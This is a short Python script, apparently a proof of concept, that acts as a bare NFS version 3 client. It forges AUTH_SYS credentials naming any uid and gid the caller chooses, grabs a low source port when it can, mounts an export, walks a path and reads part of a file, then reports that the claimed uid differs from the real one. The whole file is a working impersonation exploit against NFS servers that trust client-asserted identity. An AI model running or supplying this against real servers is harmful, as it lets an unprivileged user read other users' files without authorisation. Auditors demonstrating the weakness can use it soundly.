#!/usr/bin/python3 -I
"""A small NFS version 3 client without any right: it names a uid of its
choice in each call, as AUTH_SYS lets it.  nfs3.py SERVER EXPORT UID GID PATH"""
import os, socket, struct, sys


class Rpc:
    def __init__(self, host, port):
        self.s = socket.socket(); self.s.settimeout(20)
        self.low = False
        for p in range(700, 760):
            try:
                self.s.bind(("", p)); self.low = p; break
            except OSError:
                pass
        self.s.connect((host, port)); self.xid = 1

    def call(self, prog, vers, proc, args=b"", uid=0, gid=0):
        self.xid += 1
        cred = struct.pack(">I", 0) + text(b"x") + struct.pack(">III", uid, gid, 0)
        m = struct.pack(">IIIIII", self.xid, 0, 2, prog, vers, proc) + struct.pack(">I", 1) + text(cred) + struct.pack(">II", 0, 0) + args
        self.s.sendall(struct.pack(">I", 0x80000000 | len(m)) + m)
        got = b""
        while True:
            head = struct.unpack(">I", self.take(4))[0]
            got += self.take(head & 0x7FFFFFFF)
            if head >> 31:
                break
        if struct.unpack(">I", got[8:12])[0]:
            raise SystemExit("rpc refused " + got[8:24].hex())
        n = struct.unpack(">I", got[16:20])[0]
        at = 20 + (n + 3) // 4 * 4
        if struct.unpack(">I", got[at:at + 4])[0]:
            raise SystemExit("rpc not accepted " + got[at:at + 12].hex())
        return got[at + 4:]

    def take(self, n):
        b = b""
        while len(b) < n:
            p = self.s.recv(n - len(b))
            if not p:
                raise SystemExit("closed by the server")
            b += p
        return b


def text(b):
    return struct.pack(">I", len(b)) + b + b"\0" * (-len(b) % 4)


def handle(b):
    n = struct.unpack(">I", b[:4])[0]
    return b[4:4 + n]


def main():
    host, export, uid, gid, path = sys.argv[1], sys.argv[2], int(sys.argv[3]), int(sys.argv[4]), sys.argv[5]
    port = lambda prog, vers: struct.unpack(">I", Rpc(host, 111).call(100000, 2, 3, struct.pack(">IIII", prog, vers, 6, 0)))[0]
    m = Rpc(host, port(100005, 3))
    a = m.call(100005, 3, 1, text(export.encode()))
    if struct.unpack(">I", a[:4])[0]:
        raise SystemExit(f"mount refused, {struct.unpack('>I', a[:4])[0]}")
    fh, n = handle(a[4:]), Rpc(host, 2049)
    for part in path.split("/"):
        a = n.call(100003, 3, 3, text(fh) + text(part.encode()), uid, gid)
        if struct.unpack(">I", a[:4])[0]:
            raise SystemExit(f"lookup of {part} refused, {struct.unpack('>I', a[:4])[0]}")
        fh = handle(a[4:])
    a = n.call(100003, 3, 6, text(fh) + struct.pack(">QI", 0, 200), uid, gid)
    if struct.unpack(">I", a[:4])[0]:
        raise SystemExit(f"read refused, {struct.unpack('>I', a[:4])[0]}")
    at = 8 + (84 if struct.unpack(">I", a[4:8])[0] else 0) + 8
    print(f"my uid is {os.getuid()}, I said {uid}, source port {n.low or 'high'}, and read:", handle(a[at:]).decode())


main()
